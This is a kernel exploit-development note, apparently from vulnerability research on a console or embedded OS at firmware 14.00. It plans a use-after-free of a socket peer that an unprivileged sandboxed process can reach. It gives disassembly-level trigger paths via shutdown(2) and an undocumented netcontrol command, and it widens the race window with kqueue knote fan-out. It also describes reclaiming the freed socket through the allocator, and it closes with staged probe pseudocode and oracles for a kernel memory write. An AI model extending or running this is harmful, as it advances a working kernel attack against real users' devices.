# 0x80715b40 / sorwakeup peer-UAF — probe design (static)

Follow-up to `research/subagent_netcontrol_siblings.md` §2a. Image:
`dump/kernel_1400/kernel_1400.elf`. All addresses 14.00 unless stated.

**Correction to §2a:** the peer block is not only in `0x80715b40`. The same
unreferenced `so_peer` read/write is in the two `sorwakeup`/`sowwakeup`
callees `0x80b2d7c0` (rcv side) and `0x80b2d5a0` (snd side), which are the
actual hot path. `0x80715b40` is one of their callers. That changes the
trigger story (shutdown is still the cleanest local driver, but the helper is
far more widespread).

---

## 1. Trigger paths

### 1.1 `shutdown(2)` (undocumented as such, but confirmed by call graph)

* sysent 134, narg 2, handler `0xffffffff8073b420`, thunk `0x804708b0`.
* uap: `fd = *(u32*)uap[0]`, `how = *(u32*)(uap+8)` (0=RD, 1=WR, 2=RDWR).
* `0x8073b493 call 0x80738140` → fd→file type check (`f_type` 2/15/18).
* `0x8073b4a6 call 0x807138a0(so, how)`:
  * `0x807138a5 cmp esi,2; ja EINVAL`
  * `0x807138bc r13=[so+0x28]` (proto), `0x807138ca rax=[r13+0x58]`,
    `0x807138ce r15=[rax+0x88]` → `pr_shutdown`, CFI-checked, called.
  * **return value is ignored**; `0x807138fb cmp r14d,1; je 0x8071390e`;
    otherwise `0x80713901 call 0x807139b0(so)` **unconditionally**.
* `0x807139b0` calls `0x807139e0 call 0x80b2d870` as its **first** action
  (before any state check).
* `0x80b2d870`: `0x80b2d879 add rdi,0xf0; 0x80b2d886 call 0x806cf300`
  (locks `so->so_rcv.sb_mtx`), then `0x80b2d894 jmp 0x80b2d7c0`.

So **every** `shutdown(fd, 0)` and `shutdown(fd, 2)` re-enters the peer block,
including the second, third, … call on the same socket, and even on a
not-connected socket (pr_shutdown's error is discarded). `how=1` goes to
`0x8071390e` instead and does not call `0x80b2d870` (it may reach the send-side
twin through pr_shutdown).

Repeat rate: ~1–3 µs/call, i.e. a tight loop is 3·10^5–10^6 attempts/s.
No state is consumed by the trigger itself; the write is re-issued every call.

### 1.2 Other users of the same helper (from the call graph, exact)

`0x80b2d870` (rcv `sorwakeup`) is called from:
`0x807139b0` (shutdown), `0x809e8140` (TCP stack), `0x80b9bbb0` (AF_UNIX core),
`0x80b9c920`.

`0x80b2d790` (snd `sowwakeup`) is called from:
`0x80653f00`, `0x80808f00`, `0x80ae7a60`, `0x80ae8090`, `0x80b9bbb0`,
`0x80b9c920`, `0x80c43e50`, `0x80c7b8c0`, `0x80ca4bc0`, `0x80d6a8b0`.

`0x807160c0` (`soisdisconnected`: `or byte [so+0x11],0x20; and byte
[so+0x10],0xf1`) calls `sorwakeup` at `0x807160e7` and `sowwakeup` at
`0x80716116`; callers include `0x809e8140` (TCP), `0x80b9cf90` (AF_UNIX),
`0x80aea470`, `0x80ca4c00`. `0x80716060` (`soisconnected`) does the same at
`0x8071608a`/`0x807160a4`; sole caller `0x80aea3a0`.

These mean data arrival / connect completion / disconnect also reaches the
peer block. They are harder to drive *after* freeing the peer (the peer is the
one that must send), so `shutdown` remains the recommended driver.

### 1.3 Required state

At `0x80b2d7c0`:

```
0x80b2d7c7 or  byte [so+0x118], 0x20
0x80b2d7d1 mov rbx,[so+0x448]          ; peer capture
0x80b2d7d8 movzx eax,word [so+0x178]   ; sb_flags
0x80b2d7df test eax,0x1bc
0x80b2d7e4 je  0x80b2d7fc              ; fast path, tiny window
0x80b2d7e6 lea rsi,[so+0x88]
0x80b2d7ed mov rdi,so
0x80b2d7f0 call 0x80b2d650             ; <-- WINDOW
0x80b2d7f5 test rbx,rbx ; jne 0x80b2d813
0x80b2d813 test byte [so+0x10],1 ; jne ret
0x80b2d81a lea r14,[rbx+0xf0]
0x80b2d827 call lock(peer+0xf0)
0x80b2d82f mov word [rbx+0x76],0xa5    ; <-- USE
```

The only state needed for the *fast* (still buggy) path is a live peer
(`so+0x448 != 0`) and `so+0x10 & 1 == 0`. For the **wide** path the sb_flags
word at `so+0x178` must have any bit of `0x1bc` set. That is sticky and is set
by attaching a kqueue filter:

* `0x80715930` is the sockbuf-knote insert (`f_event` registration):
  `0x807159b2 call 0x8051c2f0` (knlist_add), then `0x807159b7 or byte
  [so+0x88+0xf1],1` → `so+0x179` bit 0 = **0x100** of the 16-bit flags at
  `so+0x178`.
* `0x80715b40` also sets `0x20` at `0x80715bdb` (and clears it at
  `0x80715c39`), and `0x80715770` sets `0x8` at `0x807158c2` (sbwait-style).

So: one `kqueue()` + `kevent(EV_ADD|EV_ENABLE, EVFILT_READ, fd)` on the driver
socket S is enough to force the wide path on every subsequent shutdown.

Data queued on S is *not* required; knote delivery walks the whole knlist and
calls each filter regardless of readiness.

## 2. Window width

Between the capture (`0x80b2d7d1`) and the use (`0x80b2d82f`) the code runs
`0x80b2d650` entirely. `0x80b2d650` = `sowakeup(so, sb)`:

| addr | action |
|---|---|
| `0x80b2d668` | `call 0x806f7c70(sb,0x58)` → `0x806f7980` (sb mbuf accounting; takes `[sb+0x48]+0x18` mutex) |
| `0x80b2d683..697` | if `sb+0xf0 & 4`: `selwakeup(sb+0xc4)` |
| `0x80b2d69c` | `call 0x8051c080(sb+0x10, 0, 1)` — **knote delivery loop** |
| `0x80b2d6ac` | `r15=[sb+0x108]` sb_upcall; CFI check vs `0xffffffff80468d80..0x804692a8`; `call r15(so,[sb+0x110],1)`; if ret==1 → `0x80716000(so,1)` clears the upcall |
| `0x80b2d6f6` | `unlock(sb+0x68)` (= `so+0xf0`) |
| `0x80b2d70b` | only if upcall returned 1: `call 0x80715b40(so)` (nested peer use) |
| `0x80b2d718` | no-upcall path: `unlock(sb+0x68)`, optional wakeup |
| `0x80b2d730` | if `[so+0x11]&2` and `[so+0x78]!=0`: tail `0x8076aad0(so+0x78,0x17,0)` |

`0x8051c080` is the widening lever. Per knote in `sb+0x10`’s TAILQ:
`r13=kn; r14=[kn+8]; rbx=[kn+0x28]; r12=rbx+0x18; lock(r12)` (a kqueue lock),
check `[kn+0x50] & 0x110`, then CFI-check and `call [kn+0x68]+0x18`
(`kn_fop->f_event`), then possibly `0x8051a7e0` (knote activate + kqueue
wakeup). So:

* N knotes on S ⇒ N × (lock + filter call). Cheap per unit (~100–500 cycles).
* knotes on *different* kqueues have *different* locks; a competing
  `kevent()` on kqueue i holds `kq_lock_i` while it scans, so T1 can block
  there. knotes on the same kqueue share one lock.
* A thread blocked in `kevent()` on one of those kqueues is woken by
  `knote_activate` **inside** the loop — a synchronisation point that tells
  userland “T1 is in the window” (see §4).

Measured limits are not known without hardware, but N in the low hundreds is
reachable with kqueue fds (each kqueue is one fd). `fcntl(F_DUPFD)`/fd limit
dependent; WebContent has at least the sockets used by probes so far.

**No deterministic single-threaded park is available** from these syscalls:
nothing in the window can be made to wait on a user-controlled fence. The two
practical options are (a) a wide probabilistic window (knote fan-out), or
(b) the wake-in-loop synchronisation in §4. qED: `kevent()`/`kqueue()` locks
are held only for short critical sections, so a “hold the kq lock” trick is
not stable.

## 3. Free and reclaim

### 3.1 sodealloc frees the peer

`close(peer_fd)` → `soo_close` (`0x805fcab0`) → `jmp 0x80710cc0` (sofree).
sofree sets `so_state |= 1` at `0x8071108d` and, when the refcount hits 0,
`0x807110ca call 0x807107c0` (**sodealloc**).

sodealloc, peer path (`so_peerfd` at `+0x444` is `fd(S)` ≠ -1 because the
peer is the cmd-0x24 master):

```
0x807107ca mov eax,[L+0x10] ; test al,1 ; je early-out
0x807107d1 and eax,0x4000 ; or eax,[L] ; jne early-out   ; qlen/refs
0x807107da test byte [L+0x15],0x10 ; jne early-out
0x807108a5..0x807108ab lock(global 0xffffffff837c8128)
0x807108b0 cmp dword [L+0x444],-1
0x807108b7 mov rdi,L ; jne 0x807108cb
0x807108cb add rdi,0x450
0x807108d6 call 0x80dc3810            ; callout_stop(L+0x450), esi=0 (NOT drain)
0x807108db mov rax,[L+0x448]          ; peer
0x807108ea mov qword [rax+0x448],0    ; peer->so_peer = NULL
0x807108fc mov qword [L+0x448],0
0x8071090d call unlock(global)
0x80710912..0x80710920 call 0x80dc3810(L+0x450), esi=1  ; callout_drain
0x80710925 call 0x80559500            ; sb destroy
0x80710961..0x807109e6 sbdestroy(L+0x1d0), sbdestroy(L+0x88),
                       0x8051c6d0(L+0x98), 0x8051c6d0(L+0x1e0)
0x807109f0 jmp 0x80710020             ; so_dtor
0x8071015f / 0x8071016b mtx_destroy(L+0x238 / L+0xf0)
0x80710170 mov rdi,[0xffffffff837b0af8] ; socket zone
0x8071017c call 0x80644ab0            ; uma_zfree(zone, L, 0)
```

T1 still holds the stale `L` in `rbx`; nothing T1 holds serialises with this
(`0x80b2d7c0` holds only `so+0xf0`; sodealloc locks `L+0xf0` and the
socket-global `0xffffffff837c8128`, a *different* mutex from the netevent
global `0xffffffff83f01840`, so there is no common lock at all). So the free is
deterministic once T2 runs inside the window.

### 3.2 Reclaim

* Zone: created at `0x807161b0` (`uma_zcreate(name@0xffffffff81547cbb,
  size=0x568, ...)`), global pointer `0xffffffff837b0af8`.
* Only allocator: `soalloc 0x8070feb0`,
  `0x8070fedc call 0x80644270(zone, 0x101)`.
* 0x101 includes **M_ZERO** (uma_zalloc tests `flags & 0x100` at `0x806448ca`
  and memsets at `0x806448e5`), so a reclaimed socket is zeroed: no stale
  `so_peer`, no stale sb_upcall.
* Same-address reclaim therefore means **another `struct socket` from the
  same zone**. No other subsystem allocates 0x568 from this zone; a different
  UMA zone cannot land there without `uma_reclaim` returning the slab to the
  VM (not reachable from WebContent in a controlled way).
* Cheapest: `socket(AF_INET, SOCK_STREAM, 0)` — one syscall. UMA’s per-CPU
  cache is LIFO, so doing `close(L); socket()` back-to-back **on the same
  thread** makes the new socket land on `L` with high probability.
* The lock at `0x80b2d827` (`peer+0xf0`) is safe on a freshly allocated
  socket because `soalloc` initialises it (`0x8070ff35 mtx_init(so+0xf0,...)`)
  before returning to userland. It is *not* safe in the tiny interval between
  `uma_zalloc` and `mtx_init`, so the probe should let `socket()` return
  before T1’s write (which is the natural ordering if T2 starts early in the
  window).

### 3.3 The CFI-guarded indirect call

`0x80b2d650` reads `[peer+0x190]` (sb_upcall) and `[peer+0x198]`
(sb_upcallarg), checks `(ptr - 0xffffffff80468d80) >> 3 <= 0xa4` against a
166-entry stub table at `0xffffffff80468d80..0xffffffff804692a8`, then calls
`ptr(peer, arg, 1)`. Each entry is an 8-byte `e9 rel32` stub; decoded targets
include `0x805fc5f0` (soo_ioctl, idx 4), `0x80b9b290` (unp_control, idx 18),
`0x80dc55e0` (bare `ret`, idx 25), `0x80715a50` (`return 0x2d`, idx 8),
`0x804eda10` (AIO-ish, idx 22), `0x80ad7ce0` (idx 132), `0x80b23a00` (idx 133).

But the value at `+0x190` is only ever installed by kernel code
(`soupcall_set` from the AIO path, which passes a whitelisted stub). A fresh
reclaimed socket has `[peer+0x190] == 0`, so `0x80b2d6b3 test r15,r15; je
0x80b2d718` skips the call entirely. It is **not** an arbitrary-call
primitive for this bug; the reachable primitive is only:

* `lock(peer+0xf0)` / `unlock(peer+0xf0)` on freed memory,
* fixed 2-byte write `0x00a5` at `peer+0x76`,
* and, if `[peer+0x178] & 0x1bc` (zero on a fresh reclaim, so skipped),
  a second `0x80b2d650(peer, peer+0x88)`.

## 4. Minimal hardware probe

### Stage A — deterministic oracle calibration (safe, no free)

Purpose: prove `cmd 0x20000024` + `shutdown` reaches the peer write, and
calibrate the accept oracle. No UAF, cannot panic.

```
socketpair(AF_UNIX, SOCK_STREAM, 0, sv)        # sv[0]=driver S, sv[1]=peer L
netcontrol(ifidx, 0x20000024, {sv[0], sv[1], -1}, 0xc)
   # fd1=sv[0] -> B=S ; fd2=sv[1] -> A=L
   # L+0x448=S, L+0x444=sv[0], S+0x448=L ; delay=-1 skips the callout
let r0 = accept(sv[1], 0, 0)                   # baseline (L+0x76 == 0)
shutdown(sv[0], SHUT_RD)                       # 0x807139b0 -> 0x80b2d870 -> 0x80b2d7c0
let r1 = accept(sv[1], 0, 0)                   # expect the 0x76 word back
```

Expected: `r1 == 0xa5` (the raw syscall returns rax=0xa5 / errno 165 with CF
set), `r0` is the normal non-listening error (calibrates at 22/35/etc.).
Repeat `shutdown` → `accept` as a loop; every iteration must return 0xa5
(the accept at `0x80739546` clears `+0x76`, the next shutdown re-writes it).
This alone proves a fully deterministic, repeatable, unprivileged path to a
write into a `struct socket` field at `+0x76`.

### Stage B — wide-window UAF (race, panic-capable)

```
socketpair(AF_UNIX, SOCK_STREAM, 0, sv)
kq[0..N-1] = kqueue(); kevent(kq[i], EV_ADD|EV_ENABLE, EVFILT_READ, sv[0])
   # sets SB_KNOTE (0x100) in S->so_rcv.sb_flags at 0x807159b7
netcontrol(ifidx, 0x20000024, {sv[0], sv[1], -1}, 0xc)
spawn T1: for (;;) shutdown(sv[0], SHUT_RD)          # hammer the window
spawn T2: usleep(~hw); close(sv[1]);                  # sodealloc(L), free
          s = socket(AF_INET, SOCK_STREAM, 0);        # LIFO reclaim of L
          usleep(~hw); r = accept(s, 0, 0);
expect r == 0xa5 from the reclaimed fd
```

Notes:
* T2 must run `close` and `socket` on the same thread/CPU. `close` +
  `socket` (~5–20 µs including sodealloc) must fit inside the `0x80b2d650`
  window; N knotes buys the time. Start T2 with a small delay so its close
  lands in a window, not between iterations.
* After `sodealloc` clears `S+0x448`, further T1 iterations capture NULL, so
  each round gives one candidate write; re-arm with a fresh `socketpair` +
  `cmd 0x24` per round (5 syscalls/round).
* Optional synchronisation: block a third thread in
  `kevent(kq[0], NULL, 0, &ev, 1, NULL)`. `0x8051c080`’s `knote_activate`
  wakes it *inside* the window; after it returns it does the close+socket.
  That removes most of the timing guesswork at the cost of one more thread.
* Hang/panic risk: only if T1 reaches `lock(peer+0xf0)` while `soalloc` is
  between `uma_zalloc` and `mtx_init` (zeroed mutex: the fast path expects the
  unlocked value 4 at `0x806cf32d`, a zero word takes the slow path at
  `0x806cf3f0` and can sleep on a non-owner), or if the slab is unmapped.
  Starting T2 early in the window makes `socket()` return long before the
  write. Run on the rebootable unit.
* If `accept` returns the normal error and no panic, the round missed the
  window or the reclaim; loop and log both return values.

### Alternative/extra oracles

* `connect(s, {sa_len=2, AF_UNIX}, 2)` reads `+0x76` at `0x80739df5` and
  returns it at `0x80739f19`/`0x80739f80` **without needing a listener**; same
  0xa5 signal, also one-shot (clears at `0x80739f1d`).
* `send`/`recv` paths read `+0x76` (`0x807157d8`, `0x80715853`, `0x80712181`)
  as a “not zero ⇒ not usable” check, so a 0xa5 corruption may also change
  their errno; use them only as secondary confirmation.
